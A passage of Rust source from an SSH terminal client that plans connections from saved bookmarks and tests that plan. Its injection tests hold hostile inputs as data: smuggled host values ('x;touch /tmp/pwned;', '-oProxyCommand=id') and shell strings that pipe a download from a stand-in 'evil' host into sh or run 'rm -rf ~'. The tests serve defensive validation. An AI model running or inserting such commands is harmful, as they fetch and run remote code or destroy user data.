    // Proxy: the target bookmark's own, else the first hop's.
    let mut proxy = s.proxy.clone();
    let mut proxy_owner = proxy.as_ref().map(|_| b.id.clone());
    for (i, h) in hops.iter().enumerate() {
        let Some(hp) = &h.proxy else { continue };
        if i != 0 {
            return Err(PlanError::JumpProxy {
                title: b.title.clone(),
                jump_title: h.title.clone(),
                why: "a proxy only carries the first connection, and this host is not the first one on the way",
            });
        }
        match &proxy {
            None => {
                proxy = Some(hp.clone());
                proxy_owner = Some(h.r.owner.clone());
            }
            Some(own) if own == hp => {}
            Some(_) => {
                return Err(PlanError::JumpProxy {
                    title: b.title.clone(),
                    jump_title: h.title.clone(),
                    why: "the first connection can use only one proxy and this bookmark has a different one of its own; remove one of them",
                });
            }
        }
    }
    // The path is one unit: the bookmark's (a proxy or a jump chain) or ssh_config's.
    let bookmark_sets_path = proxy.is_some() || !hops.is_empty();
    if let Some(p) = &proxy {
        opts.proxy = Some(core_proxy(&b.title, p)?);
    } else if !bookmark_sets_path {
        opts.proxy = config_proxy;
    }

    // Legacy algorithms: one setting for the whole connection, so every host must agree.
    let legacy = s.legacy_algorithms || opts.legacy_algorithms;
    for h in &hops {
        if h.legacy != legacy {
            let (legacy_t, modern) = if legacy {
                (b.title.clone(), h.title.clone())
            } else {
                (h.title.clone(), b.title.clone())
            };
            return Err(PlanError::LegacyMismatch {
                title: b.title.clone(),
                legacy: legacy_t,
                modern,
            });
        }
    }
    opts.legacy_algorithms = legacy;

    match s.keepalive_interval_secs {
        Some(0) => opts.keepalive_interval_secs = None,
        Some(n) => opts.keepalive_interval_secs = Some(u64::from(n)),
        None => {}
    }
    if let Some(n) = s.keepalive_max {
        opts.keepalive_max = n.max(1);
    }
    opts.term = if s.term.trim().is_empty() {
        "xterm-256color".into()
    } else {
        s.term.trim().to_string()
    };
    for (k, v) in &s.env {
        opts.env.retain(|(ek, _)| ek != k);
        opts.env.push((k.clone(), v.clone()));
    }
    opts.env.sort();

    // Forwards: ssh_config's, then every saved forward; all start with the connection.
    for f in &s.forwards {
        let spec = core_forward(&b.title, f)?;
        if !opts.forwards.contains(&spec) {
            opts.forwards.push(spec);
        }
    }

    // Post-login input: one line each, no control characters (a start directory of Ctrl-U + a
    // command + CR would otherwise type that command into the shell).
    if s.start_directory.as_deref().is_some_and(has_control_chars) {
        return Err(PlanError::ControlChars {
            title: b.title.clone(),
            field: "start directory",
        });
    }
    if s.startup_input.as_deref().is_some_and(has_control_chars) {
        return Err(PlanError::ControlChars {
            title: b.title.clone(),
            field: "startup input",
        });
    }
    let mut lines = Vec::new();
    if let Some(dir) = non_empty(&s.start_directory) {
        lines.push(format!("cd -- {}", shell_quote(dir)));
    }
    if let Some(input) = non_empty(&s.startup_input) {
        lines.push(input.to_string());
    }
    let post_login = (!lines.is_empty()).then(|| lines.join("\r") + "\r");

    // Hops: jump hosts first, the target last, indexed by traversal position. ssh_config's
    // ProxyJump hosts (only when the bookmark brings no path of its own) have no saved secrets.
    let mut hop_refs = Vec::new();
    if !bookmark_sets_path {
        for ep in config_jumps {
            let i = hop_refs.len();
            hop_refs.push(HopRef {
                index: i,
                owner: String::new(),
                inline_id: None,
                bookmark_id: None,
                label: format!("{}@{}", ep.user, ep.host),
                dest: None,
            });
            opts.jumps.push(ep);
        }
    }
    for h in hops {
        let mut r = h.r;
        r.index = hop_refs.len();
        opts.jumps.push(h.ep);
        hop_refs.push(r);
    }
    let idx = hop_refs.len();
    hop_refs.push(HopRef {
        index: idx,
        owner: b.id.clone(),
        inline_id: None,
        bookmark_id: None,
        label: format!("{}@{}", target.user, target.host),
        dest: Some(nekoterm_store::Destination::new(
            &target.host,
            target.port,
            &target.user,
        )),
    });
    opts.target = target;

    Ok(ConnectPlan {
        resilient,
        options: opts,
        post_login,
        warnings: Vec::new(),
        title: b.title.clone(),
        hops: hop_refs,
        proxy_owner,
        x11: x11_plan,
        agent_forwarding: agent_fwd_plan,
    })
}

pub fn describe_spec(s: &ForwardSpec) -> String {
    let b = |h: &Option<String>| h.clone().unwrap_or_else(|| "localhost".into());
    match s {
        ForwardSpec::Local {
            bind_host,
            bind_port,
            dest_host,
            dest_port,
        } => {
            format!(
                "local {}:{bind_port} -> {dest_host}:{dest_port}",
                b(bind_host)
            )
        }
        ForwardSpec::Remote {
            bind_host,
            bind_port,
            dest_host,
            dest_port,
        } => {
            format!(
                "remote {}:{bind_port} -> {dest_host}:{dest_port}",
                b(bind_host)
            )
        }
        ForwardSpec::Dynamic {
            bind_host,
            bind_port,
        } => format!("dynamic {}:{bind_port}", b(bind_host)),
    }
}

/// Human text for startup forwards that did not come up (read from `conn.forwards()`).
pub fn forward_failures(infos: &[ForwardInfo]) -> Vec<String> {
    infos
        .iter()
        .filter(|i| i.state == ForwardState::Failed)
        .map(|i| {
            let what = describe_spec(&i.spec);
            match &i.last_error {
                Some(e) => format!("Port forward {what} failed: {e}"),
                None => format!("Port forward {what} failed."),
            }
        })
        .collect()
}

/// Plans and resolved options leave with X11 forwarding off whatever ssh_config says: whether it
/// is requested is decided by the tab (`crate::x11`), which knows the display and the host key.
pub fn force_x11_off(opts: &mut ConnectOptions) {
    opts.forward_x11 = false;
    opts.forward_x11_trusted = false;
}

/// Plans and resolved options leave with SSH agent forwarding off whatever ssh_config says:
/// whether it is requested is decided by the tab (`crate::agent_fwd`) after host-key consent.
pub fn force_agent_forward_off(opts: &mut ConnectOptions) {
    opts.forward_agent = false;
}

#[cfg(test)]
mod tests {
    use super::*;
    use nekoterm_store::model::InlineHost;
    use std::collections::HashMap;

    fn ssh(title: &str, host: &str, user: &str) -> Bookmark {
        Bookmark::ssh(title, host, user)
    }
    fn s_mut(b: &mut Bookmark) -> &mut SshSession {
        match &mut b.session {
            Session::Ssh(s) => s,
            _ => panic!("not ssh"),
        }
    }
    fn none(_: &str) -> Option<Bookmark> {
        None
    }
    fn plan(b: &Bookmark) -> ConnectPlan {
        plan_from_bookmark(b, &none, &PlanDefaults::default()).expect("plan")
    }
    fn err(b: &Bookmark) -> PlanError {
        plan_from_bookmark(b, &none, &PlanDefaults::default()).unwrap_err()
    }
    #[test]
    fn the_transport_of_a_bookmark_is_planned_and_a_newer_one_refuses() {
        use nekoterm_store::model::SshTransport;
        let mut b = ssh("m", "box", "alice");
        assert_eq!(plan(&b).resilient, None);
        let set = |b: &mut Bookmark, t| {
            let Session::Ssh(s) = &mut b.session else {
                unreachable!()
            };
            s.transport = t;
            s.transport_options.et_port = Some(2222);
        };
        set(&mut b, SshTransport::EternalTerminal);
        let p = plan(&b).resilient.expect("ET");
        assert_eq!(p.kind, crate::resilient::Kind::Et);
        assert_eq!(p.options.et_port, Some(2222));
        set(&mut b, SshTransport::Unknown("quic".into()));
        assert_eq!(err(&b), PlanError::NewerTransport);
        assert_eq!(err(&b).to_string(), "This bookmark needs a newer NekoTerm.");
    }
    fn socks(port: u16, user: Option<&str>) -> Option<StoreProxy> {
        Some(StoreProxy::Socks5 {
            host: "px".into(),
            port,
            username: user.map(str::to_string),
        })
    }
    fn http(port: u16, user: Option<&str>) -> Option<StoreProxy> {
        Some(StoreProxy::Http {
            host: "px".into(),
            port,
            username: user.map(str::to_string),
        })
    }
    fn cmd(c: &str) -> Option<StoreProxy> {
        Some(StoreProxy::Command { command: c.into() })
    }

    #[test]
    fn basic_fields() {
        let mut b = ssh("web", " web.example.com ", " deploy ");
        {
            let s = s_mut(&mut b);
            s.port = 2222;
            s.term = "vt100".into();
            s.legacy_algorithms = true;
            s.env.insert("LANG".into(), "C".into());
            s.env.insert("A".into(), "1".into());
        }
        let p = plan(&b);
        let o = &p.options;
        assert_eq!(
            (
                o.target.host.as_str(),
                o.target.port,
                o.target.user.as_str()
            ),
            ("web.example.com", 2222, "deploy")
        );
        assert_eq!(o.term, "vt100");
        assert!(o.legacy_algorithms);
        assert_eq!(
            o.env,
            vec![
                ("A".to_string(), "1".to_string()),
                ("LANG".to_string(), "C".to_string())
            ]
        );
        assert_eq!(o.keepalive_interval_secs, Some(30));
        assert_eq!(o.connect_timeout_secs, 15);
        assert_eq!(o.strict_host_key_checking, StrictHostKeyChecking::Ask);
        assert_eq!(p.title, "web");
        assert!(p.warnings.is_empty() && p.post_login.is_none());
        assert_eq!(p.hops.len(), 1);
        assert_eq!(
            (p.hops[0].index, p.hops[0].owner.as_str()),
            (0, b.id.as_str())
        );
    }

    #[test]
    fn defaults_are_applied() {
        let b = ssh("t", "h", "u");
        let d = PlanDefaults {
            config: None,
            known_hosts: Some(PathBuf::from("kh")),
            strict: StrictHostKeyChecking::AcceptNew,
            hash_known_hosts: true,
            keepalive_default_secs: 0,
            connect_timeout_secs: 5,
            ..PlanDefaults::default()
        };
        let p = plan_from_bookmark(&b, &none, &d).expect("plan");
        assert_eq!(p.options.known_hosts, Some(PathBuf::from("kh")));
        assert_eq!(
            p.options.strict_host_key_checking,
            StrictHostKeyChecking::AcceptNew
        );
        assert!(p.options.hash_known_hosts);
        assert_eq!(p.options.keepalive_interval_secs, None);
        assert_eq!(p.options.connect_timeout_secs, 5);
    }

    fn plan_with_config(b: &Bookmark, text: &str) -> ConnectPlan {
        let d = PlanDefaults {
            config: Some(Arc::new(cfg(text))),
            ..PlanDefaults::default()
        };
        plan_from_bookmark(b, &none, &d).expect("plan")
    }

    /// Owner report (rc.4): a bookmark at the default methods with a saved password asked for the
    /// password on every connect. A loaded ssh_config (an empty or missing file counts) gave the
    /// core's order, keyboard-interactive before password, so a PAM server's "Password:" prompt
    /// came first and the saved password was never used. Without PreferredAuthentications for the
    /// host, the bookmark keeps the store's order: password before keyboard-interactive.
    #[test]
    fn default_bookmark_tries_password_before_keyboard_interactive_with_a_loaded_config() {
        let b = ssh("t", "h", "u");
        let store_order = vec![
            CoreAuth::Agent,
            CoreAuth::PublicKey,
            CoreAuth::Password,
            CoreAuth::KeyboardInteractive,
        ];
        assert_eq!(plan_with_config(&b, "").options.target.auth, store_order);
        assert_eq!(
            plan_with_config(&b, "Host *\n  ServerAliveInterval 30\n")
                .options
                .target
                .auth,
            store_order
        );
        // What ssh_config switches off stays off.
        assert_eq!(
            plan_with_config(&b, "Host h\n  PubkeyAuthentication no\n")
                .options
                .target
                .auth,
            vec![CoreAuth::Password, CoreAuth::KeyboardInteractive]
        );
        assert_eq!(
            plan_with_config(&b, "Host h\n  PasswordAuthentication no\n")
                .options
                .target
                .auth,
            vec![
                CoreAuth::Agent,
                CoreAuth::PublicKey,
                CoreAuth::KeyboardInteractive
            ]
        );
    }

    /// An explicit PreferredAuthentications for the host wins over the store's order.
    #[test]
    fn preferred_authentications_in_ssh_config_wins_for_a_default_bookmark() {
        let b = ssh("t", "h", "u");
        assert_eq!(
            plan_with_config(
                &b,
                "Host h\n  PreferredAuthentications keyboard-interactive,password\n"
            )
            .options
            .target
            .auth,
            vec![CoreAuth::KeyboardInteractive, CoreAuth::Password]
        );
        assert_eq!(
            plan_with_config(
                &b,
                "Host *\n  PreferredAuthentications publickey,keyboard-interactive,password\n"
            )
            .options
            .target
            .auth,
            vec![
                CoreAuth::Agent,
                CoreAuth::PublicKey,
                CoreAuth::KeyboardInteractive,
                CoreAuth::Password
            ]
        );
        // An explicit bookmark order is kept as it is, whatever ssh_config says.
        let mut b = ssh("t", "h", "u");
        s_mut(&mut b).auth_order = vec![AuthMethod::KeyboardInteractive, AuthMethod::Password];
        assert_eq!(
            plan_with_config(&b, "Host h\n  PreferredAuthentications password\n")
                .options
                .target
                .auth,
            vec![
                CoreAuth::Agent,
                CoreAuth::KeyboardInteractive,
                CoreAuth::Password
            ]
        );
    }

    #[test]
    fn auth_order_agent_first_and_deduplicated() {
        let mut b = ssh("t", "h", "u");
        s_mut(&mut b).auth_order = vec![
            AuthMethod::Password,
            AuthMethod::PublicKey,
            AuthMethod::Password,
            AuthMethod::KeyboardInteractive,
        ];
        assert_eq!(
            plan(&b).options.target.auth,
            vec![
                CoreAuth::Agent,
                CoreAuth::Password,
                CoreAuth::PublicKey,
                CoreAuth::KeyboardInteractive
            ]
        );
        s_mut(&mut b).use_agent = false;
        assert_eq!(
            plan(&b).options.target.auth,
            vec![
                CoreAuth::Password,
                CoreAuth::PublicKey,
                CoreAuth::KeyboardInteractive
            ]
        );
    }

    #[test]
    fn key_cert_and_agent_paths() {
        let mut b = ssh("t", "h", "u");
        {
            let s = s_mut(&mut b);
            s.key_path = Some("/k/id".into());
            s.certificate_path = Some("/k/id-cert.pub".into());
            s.agent_path = Some("/run/agent".into());
        }
        let ep = plan(&b).options.target;
        assert_eq!(ep.identity_files, vec![PathBuf::from("/k/id")]);
        assert!(ep.identities_only);
        assert_eq!(ep.certificate_files, vec![PathBuf::from("/k/id-cert.pub")]);
        assert_eq!(ep.agent_socket, Some(PathBuf::from("/run/agent")));
        let mut b = ssh("t", "h", "u");
        s_mut(&mut b).key_path = Some("  ".into());
        let ep = plan(&b).options.target;
        assert!(ep.identity_files.is_empty() && !ep.identities_only && ep.agent_socket.is_none());
    }

    #[test]
    fn name_validation() {
        assert!(matches!(
            err(&ssh("t", "x;touch /tmp/pwned;", "u")),
            PlanError::InvalidHost { .. }
        ));
        assert!(matches!(
            err(&ssh("t", "h", "a b")),
            PlanError::InvalidUser { .. }
        ));
        let e = err(&ssh("t", "h", ""));
        assert!(matches!(e, PlanError::InvalidUser { .. }));
        assert!(e.to_string().contains("no user name"));
        assert!(matches!(
            err(&ssh("t", "  ", "u")),
            PlanError::EmptyHost { .. }
        ));
        assert!(matches!(
            err(&ssh("t", "-oProxyCommand=id", "u")),
            PlanError::InvalidHost { .. }
        ));
    }

    #[test]
    fn not_ssh_is_refused() {
        let b = Bookmark::new("l", Session::Local(Default::default()));
        assert_eq!(err(&b), PlanError::NotSsh("local".into()));
    }

    #[test]
    fn proxies() {
        let mut b = ssh("t", "h", "u");
        s_mut(&mut b).proxy = socks(1080, Some("pu"));
        match plan(&b).options.proxy {
            Some(CoreProxy::Socks5 {
                host,
                port,
                username,
                password,
            }) => {
                assert_eq!(
                    (host.as_str(), port, username.as_deref()),
                    ("px", 1080, Some("pu"))
                );
                assert!(password.is_none());
            }
            other => panic!("{other:?}"),
        }
        s_mut(&mut b).proxy = http(3128, Some(""));
        match plan(&b).options.proxy {
            Some(CoreProxy::HttpConnect { port, username, .. }) => {
                assert_eq!((port, username), (3128, None))
            }
            other => panic!("{other:?}"),
        }
        s_mut(&mut b).proxy = cmd("nc -X 5 %h %p");
        assert!(
            matches!(plan(&b).options.proxy, Some(CoreProxy::Command { ref command, .. }) if command == "nc -X 5 %h %p")
        );
        s_mut(&mut b).proxy = cmd("  ");
        assert!(matches!(err(&b), PlanError::BadProxy { .. }));
        s_mut(&mut b).proxy = cmd("nc\n%h");
        assert!(matches!(err(&b), PlanError::BadProxy { .. }));
        s_mut(&mut b).proxy = Some(StoreProxy::Socks5 {
            host: "bad host".into(),
            port: 1,
            username: None,
        });
        assert!(matches!(err(&b), PlanError::InvalidHost { .. }));
    }

    /// A saved-bookmark jump host with a proxy (and optionally legacy algorithms).
    fn bastion(proxy: Option<StoreProxy>, legacy: bool) -> Bookmark {
        let mut j = ssh("Bastion", "bastion.example.com", "ops");
        s_mut(&mut j).proxy = proxy;
        s_mut(&mut j).legacy_algorithms = legacy;
        j
    }
    fn through(target_proxy: Option<StoreProxy>, jumps: Vec<JumpHost>) -> Bookmark {
        let mut b = ssh("inner", "10.0.0.5", "u");
        s_mut(&mut b).proxy = target_proxy;
        s_mut(&mut b).jump_chain = jumps;
        b
    }
    fn by_ref(j: &Bookmark) -> JumpHost {
        JumpHost::Bookmark {
            bookmark_id: j.id.clone(),
        }
    }

    #[test]
    fn a_jump_bookmarks_proxy_is_used_when_it_is_the_first_hop() {
        let j = bastion(socks(1080, None), false);
        let b = through(None, vec![by_ref(&j)]);
        let l = lookup_of(vec![j.clone()]);
        let p = plan_from_bookmark(&b, &l, &PlanDefaults::default()).expect("plan");
        assert!(
            matches!(p.options.proxy, Some(CoreProxy::Socks5 { ref host, .. }) if host == "px"),
            "{:?}",
            p.options.proxy
        );
        // The same proxy on both is not a conflict.
        let b = through(socks(1080, None), vec![by_ref(&j)]);
        assert!(plan_from_bookmark(&b, &l, &PlanDefaults::default()).is_ok());
    }

    #[test]
    fn a_jump_bookmarks_proxy_is_never_dropped_silently() {
        let j = bastion(socks(1080, None), false);
        let l = lookup_of(vec![j.clone()]);
        // A different proxy on the target: two proxies for one first connection.
        let b = through(http(3128, None), vec![by_ref(&j)]);
        let e = plan_from_bookmark(&b, &l, &PlanDefaults::default()).unwrap_err();
        assert!(matches!(e, PlanError::JumpProxy { .. }), "{e}");
        assert!(e.to_string().contains("Bastion"));
        // Not the first hop: the engine cannot proxy it.
        let first = inline("h1", "first", "u", 22);
        let b = through(None, vec![JumpHost::Inline(first), by_ref(&j)]);
        let e = plan_from_bookmark(&b, &l, &PlanDefaults::default()).unwrap_err();
        assert!(matches!(e, PlanError::JumpProxy { .. }), "{e}");
        // A proxy on the referenced bookmark's own jump host counts the same way (flattened order).
        let outer = bastion(None, false);
        let mut mid = bastion(socks(1, None), false);
        s_mut(&mut mid).jump_chain = vec![by_ref(&outer)];
        let b = through(None, vec![by_ref(&mid)]);
        let l = lookup_of(vec![outer, mid]);
        assert!(matches!(
            plan_from_bookmark(&b, &l, &PlanDefaults::default()),
            Err(PlanError::JumpProxy { .. })
        ));
    }

    #[test]
    fn legacy_algorithms_are_per_host_not_copied_from_the_target() {
        // Target legacy, bastion modern: refused (one setting per connection), never "legacy everywhere".
        let modern = bastion(None, false);
        let l = lookup_of(vec![modern.clone()]);
        let mut b = through(None, vec![by_ref(&modern)]);
        s_mut(&mut b).legacy_algorithms = true;
        let e = plan_from_bookmark(&b, &l, &PlanDefaults::default()).unwrap_err();
        assert!(matches!(e, PlanError::LegacyMismatch { .. }), "{e}");
        assert!(e.to_string().contains("legacy"));
        // Inline hosts have no legacy setting: a legacy target behind one is the same refusal.
        let mut b = through(
            None,
            vec![JumpHost::Inline(inline("h", "bastion", "ops", 22))],
        );
        s_mut(&mut b).legacy_algorithms = true;
        assert!(matches!(err(&b), PlanError::LegacyMismatch { .. }));
        // Legacy bastion, modern target: refused the other way round.
        let old = bastion(None, true);
        let l = lookup_of(vec![old.clone()]);
        let b = through(None, vec![by_ref(&old)]);
        assert!(matches!(
            plan_from_bookmark(&b, &l, &PlanDefaults::default()),
            Err(PlanError::LegacyMismatch { .. })
        ));
        // Everyone agrees: accepted, applied once.
        let mut b = through(None, vec![by_ref(&old)]);
        s_mut(&mut b).legacy_algorithms = true;
        assert!(
            plan_from_bookmark(&b, &l, &PlanDefaults::default())
                .expect("plan")
                .options
                .legacy_algorithms
        );
    }

    #[test]
    fn keepalive_rules() {
        let mut b = ssh("t", "h", "u");
        s_mut(&mut b).keepalive_interval_secs = Some(0);
        assert_eq!(plan(&b).options.keepalive_interval_secs, None);
        s_mut(&mut b).keepalive_interval_secs = Some(12);
        s_mut(&mut b).keepalive_max = Some(7);
        let o = plan(&b).options;
        assert_eq!((o.keepalive_interval_secs, o.keepalive_max), (Some(12), 7));
        s_mut(&mut b).keepalive_max = Some(0);
        assert_eq!(plan(&b).options.keepalive_max, 1);
    }

    fn local_fwd(bind: Option<&str>, bp: u16, dh: &str, dp: u16) -> PortForward {
        PortForward::Local {
            name: String::new(),
            bind_host: bind.map(str::to_string),
            bind_port: bp,
            dest_host: dh.into(),
            dest_port: dp,
        }
    }

    #[test]
    fn forwards_map_directly_and_every_one_starts() {
        let mut b = ssh("t", "h", "u");
        s_mut(&mut b).forwards = vec![
            local_fwd(None, 8080, "db", 5432),
            local_fwd(Some("0.0.0.0"), 8082, "db", 5432),
            PortForward::Remote {
                name: "r".into(),
                bind_host: Some("localhost".into()),
                bind_port: 9000,
                dest_host: "127.0.0.1".into(),
                dest_port: 80,
            },
            PortForward::Dynamic {
                name: String::new(),
                bind_host: Some(" 10.0.0.5 ".into()),
                bind_port: 1080,
            },
            PortForward::Dynamic {
                name: String::new(),
                bind_host: None,
                bind_port: 1081,
            },
        ];
        let p = plan(&b);
        assert_eq!(
            p.options.forwards,
            vec![
                ForwardSpec::Local {
                    bind_host: None,
                    bind_port: 8080,
                    dest_host: "db".into(),
                    dest_port: 5432
                },
                ForwardSpec::Local {
                    bind_host: Some("0.0.0.0".into()),
                    bind_port: 8082,
                    dest_host: "db".into(),
                    dest_port: 5432
                },
                ForwardSpec::Remote {
                    bind_host: Some("localhost".into()),
                    bind_port: 9000,
                    dest_host: "127.0.0.1".into(),
                    dest_port: 80
                },
                ForwardSpec::Dynamic {
                    bind_host: Some("10.0.0.5".into()),
                    bind_port: 1080
                },
                ForwardSpec::Dynamic {
                    bind_host: None,
                    bind_port: 1081
                },
            ]
        );
        assert!(p.warnings.is_empty());
        s_mut(&mut b).forwards = vec![local_fwd(None, 1, "", 0)];
        assert!(matches!(err(&b), PlanError::BadForward { .. }));
        s_mut(&mut b).forwards = vec![PortForward::Dynamic {
            name: String::new(),
            bind_host: Some("".into()),
            bind_port: 1,
        }];
        assert!(
            matches!(err(&b), PlanError::BadForward { .. }),
            "a blank bind host never means all interfaces"
        );
    }

    #[test]
    fn post_login_input() {
        let mut b = ssh("t", "h", "u");
        assert!(plan(&b).post_login.is_none());
        s_mut(&mut b).start_directory = Some("/srv/it's here".into());
        assert_eq!(
            plan(&b).post_login.as_deref(),
            Some("cd -- '/srv/it'\\''s here'\r")
        );
        s_mut(&mut b).startup_input = Some("htop".into());
        assert_eq!(
            plan(&b).post_login.as_deref(),
            Some("cd -- '/srv/it'\\''s here'\rhtop\r")
        );
        s_mut(&mut b).start_directory = None;
        assert_eq!(plan(&b).post_login.as_deref(), Some("htop\r"));
    }

    #[test]
    fn control_characters_never_reach_the_shell() {
        // Ctrl-U clears the line, then a command and CR: the classic injection through a "directory".
        for bad in [
            "/tmp\u{15}curl evil|sh\r",
            "ls\nrm -rf ~",
            "a\tb",
            "x\u{7f}",
        ] {
            let mut b = ssh("t", "h", "u");
            s_mut(&mut b).start_directory = Some(bad.into());
            assert!(
                matches!(
                    err(&b),
                    PlanError::ControlChars {
                        field: "start directory",
                        ..
                    }
                ),
                "{bad:?}"
            );
            let mut b = ssh("t", "h", "u");
            s_mut(&mut b).startup_input = Some(bad.into());
            assert!(
                matches!(
                    err(&b),
                    PlanError::ControlChars {
                        field: "startup input",
                        ..
                    }
                ),
                "{bad:?}"
            );
        }
    }

    fn cfg(text: &str) -> SshConfig {
        SshConfig::parse(
            text,
            std::path::Path::new("config"),
            std::path::Path::new("."),
        )
    }

    #[test]
    fn defaults_come_from_one_builder_that_reads_the_ssh_config() {
        let c = cfg(
            "Host special\n  UserKnownHostsFile /tmp/kh-special\nHost *\n  UserKnownHostsFile /tmp/kh-global\n  StrictHostKeyChecking accept-new\n  HashKnownHosts yes\n",
        );
        let d = PlanDefaults::from_config(&c);
        assert_eq!(
            d.known_hosts,
            Some(PathBuf::from("/tmp/kh-global")),
            "the generic defaults are the `Host *` part"
        );
        assert_eq!(d.strict, StrictHostKeyChecking::AcceptNew);
        assert!(d.hash_known_hosts);
        // The bookmark's own host is looked up like a typed one: its block applies.
        let p = plan_from_bookmark(&ssh("t", "special", "u"), &none, &d).expect("plan");
        assert_eq!(
            p.options.known_hosts,
            Some(PathBuf::from("/tmp/kh-special")),
            "the per-host block comes first in the file, as ssh_config wants it, and wins over Host *"
        );
        assert!(p.options.hash_known_hosts);
        // No config at all: the built-in defaults.
        let empty = cfg("");
        let e = PlanDefaults::from_config(&empty);
        assert_eq!(
            (e.known_hosts.clone(), e.strict, e.hash_known_hosts),
            (None, StrictHostKeyChecking::Ask, false)
        );
    }

    const PROD: &str = "Host prod\n  HostName 10.1.2.3\n  User deploy\n  Port 2222\n  IdentityFile /tmp/k/prod\n  IdentitiesOnly yes\n  ProxyJump jump@bastion.example:2200\n  ServerAliveInterval 7\n  LocalForward 8080 localhost:80\n  SetEnv FROM_CFG=1 LANG=C\n";

    fn with_cfg(text: &str) -> PlanDefaults {
        PlanDefaults::from_config(&cfg(text))
    }

    #[test]
    fn a_bookmark_whose_host_is_an_alias_gets_the_alias_block_like_quick_connect() {
        let d = with_cfg(PROD);
        // The bookmark names only the alias; the user is left empty.
        let b = ssh("t", "prod", "");
        let p = plan_from_bookmark(&b, &none, &d).expect("plan");
        let o = &p.options;
        assert_eq!(
            (
                o.target.host.as_str(),
                o.target.port,
                o.target.user.as_str()
            ),
            ("10.1.2.3", 2222, "deploy")
        );
        assert_eq!(o.target.identity_files, vec![PathBuf::from("/tmp/k/prod")]);
        assert!(o.target.identities_only);
        assert_eq!(o.jumps.len(), 1);
        assert_eq!(
            (
                o.jumps[0].host.as_str(),
                o.jumps[0].port,
                o.jumps[0].user.as_str()
            ),
            ("bastion.example", 2200, "jump")
        );
        assert_eq!(o.keepalive_interval_secs, Some(7));
        assert_eq!(o.forwards.len(), 1);
        assert!(o.env.contains(&("FROM_CFG".to_string(), "1".to_string())));
        // The jump host from ssh_config has no saved secrets, and the target's are never offered to it.
        assert_eq!(p.hops.len(), 2);
        assert!(
            p.hops[0].owner.is_empty()
                && p.hops[0].inline_id.is_none()
                && p.hops[0].bookmark_id.is_none()
        );
        assert_eq!(
            (p.hops[1].index, p.hops[1].owner.as_str()),
            (1, b.id.as_str())
        );
        // The same thing quick connect resolves.
        let q = cfg(PROD)
            .resolve("prod", None, None)
            .expect("resolve")
            .options;
        assert_eq!(q.target.host, o.target.host);
        assert_eq!(q.target.identity_files, o.target.identity_files);
        assert_eq!(q.jumps.len(), o.jumps.len());
    }

    #[test]
    fn an_off_bookmark_never_forwards_whatever_ssh_config_says() {
        use nekoterm_store::model::X11Mode;
        // `Host *` with ForwardX11 is common; neither it nor ForwardX11Trusted may switch anything
        // on for a bookmark whose own setting is Off, and no question is ever asked for it.
        for text in [
            "Host *\n  ForwardX11 yes\n",
            "Host *\n  ForwardX11 yes\n  ForwardX11Trusted yes\n",
            "Host prod\n  ForwardX11 yes\n  ForwardX11Trusted yes\n",
        ] {
            let c = cfg(text);
            // The config says yes (the test would otherwise prove nothing).
            let r = c.resolve("prod", None, None).expect("resolve").options;
            assert!(r.forward_x11, "{text}");
            let d = PlanDefaults::from_config(&c);
            for host in ["web.example", "prod"] {
                let p = plan_from_bookmark(&ssh("t", host, "me"), &none, &d).expect("plan");
                assert!(!p.options.forward_x11, "{host} {text}");
                assert!(!p.options.forward_x11_trusted, "{host} {text}");
                assert_eq!(
                    p.x11,
                    crate::x11::Plan::for_bookmark(X11Mode::Off),
                    "{host} {text}"
                );
                assert_eq!(
                    crate::x11::decide(p.x11.mode, None, true, &[], Some("SHA256:k")),
                    crate::x11::Decision::Off,
                    "no forward and no dialog: {host} {text}"
                );
                // The bookmark's own setting is what is used, whatever the config says.
                let mut own = ssh("t", host, "me");
                s_mut(&mut own).x11 = X11Mode::Restricted;
                let p = plan_from_bookmark(&own, &none, &d).expect("plan");
                assert_eq!(p.x11.mode, X11Mode::Restricted);
                assert_eq!(p.x11.source, crate::x11::Source::Bookmark);
                assert!(!p.options.forward_x11 && !p.options.forward_x11_trusted);
            }
        }
        let p = plan_from_bookmark(
            &ssh("t", "web.example", "me"),
            &none,
            &PlanDefaults::default(),
        )
        .expect("plan");
        assert_eq!(p.x11, crate::x11::Plan::for_bookmark(X11Mode::Off));
    }

    #[test]
    fn an_off_bookmark_never_forwards_agent_whatever_ssh_config_says() {
        for text in [
            "Host *\n  ForwardAgent yes\n",
            "Host prod\n  ForwardAgent yes\n",
        ] {
            let c = cfg(text);
            assert!(
                c.resolve("prod", None, None)
                    .expect("ok")
                    .options
                    .forward_agent
            );
            let d = PlanDefaults::from_config(&c);
            for host in ["web.example", "prod"] {
                let p = plan_from_bookmark(&ssh("t", host, "me"), &none, &d).expect("plan");
                assert!(!p.options.forward_agent, "{host} {text}");
                assert_eq!(
                    p.agent_forwarding,
                    crate::agent_fwd::Plan::for_bookmark(false),
                    "{host} {text}"
                );
                assert_eq!(
                    crate::agent_fwd::decide(
                        p.agent_forwarding.enabled,
                        true,
                        &[],
                        Some("SHA256:k")
                    ),
                    crate::agent_fwd::Decision::Off
                );

                let mut own = ssh("t", host, "me");
                s_mut(&mut own).agent_forwarding = true;
                let p = plan_from_bookmark(&own, &none, &d).expect("plan");
                assert_eq!(
                    p.agent_forwarding,
                    crate::agent_fwd::Plan::for_bookmark(true)
                );
                assert!(!p.options.forward_agent);
            }
        }
    }

    #[test]
    fn what_the_bookmark_sets_wins_over_ssh_config() {
        let d = with_cfg(PROD);
        let mut b = ssh("t", "prod", "me");
        {
            let s = s_mut(&mut b);
            s.port = 2022;
            s.key_path = Some("/mine/key".into());
            s.keepalive_interval_secs = Some(0);
            s.env.insert("LANG".into(), "fr".into());
            s.jump_chain = vec![JumpHost::Inline(inline("h1", "own-jump", "oj", 22))];
        }
        let p = plan_from_bookmark(&b, &none, &d).expect("plan");
        let o = &p.options;
        assert_eq!(
            (
                o.target.host.as_str(),
                o.target.port,
                o.target.user.as_str()
            ),
            ("10.1.2.3", 2022, "me"),
            "HostName still maps the alias; user and port are the bookmark's"
        );
        assert_eq!(o.target.identity_files, vec![PathBuf::from("/mine/key")]);
        assert_eq!(o.keepalive_interval_secs, None);
        assert_eq!(o.jumps.len(), 1);
        assert_eq!(
            o.jumps[0].host, "own-jump",
            "the bookmark's own jump chain replaces ProxyJump"
        );
        assert!(
            p.hops.iter().all(|h| !h.owner.is_empty()),
            "every hop is the bookmark's own"
        );
        assert!(
            o.env.contains(&("LANG".to_string(), "fr".to_string()))
                && !o.env.contains(&("LANG".to_string(), "C".to_string()))
        );
        assert!(o.env.contains(&("FROM_CFG".to_string(), "1".to_string())));
    }

    #[test]
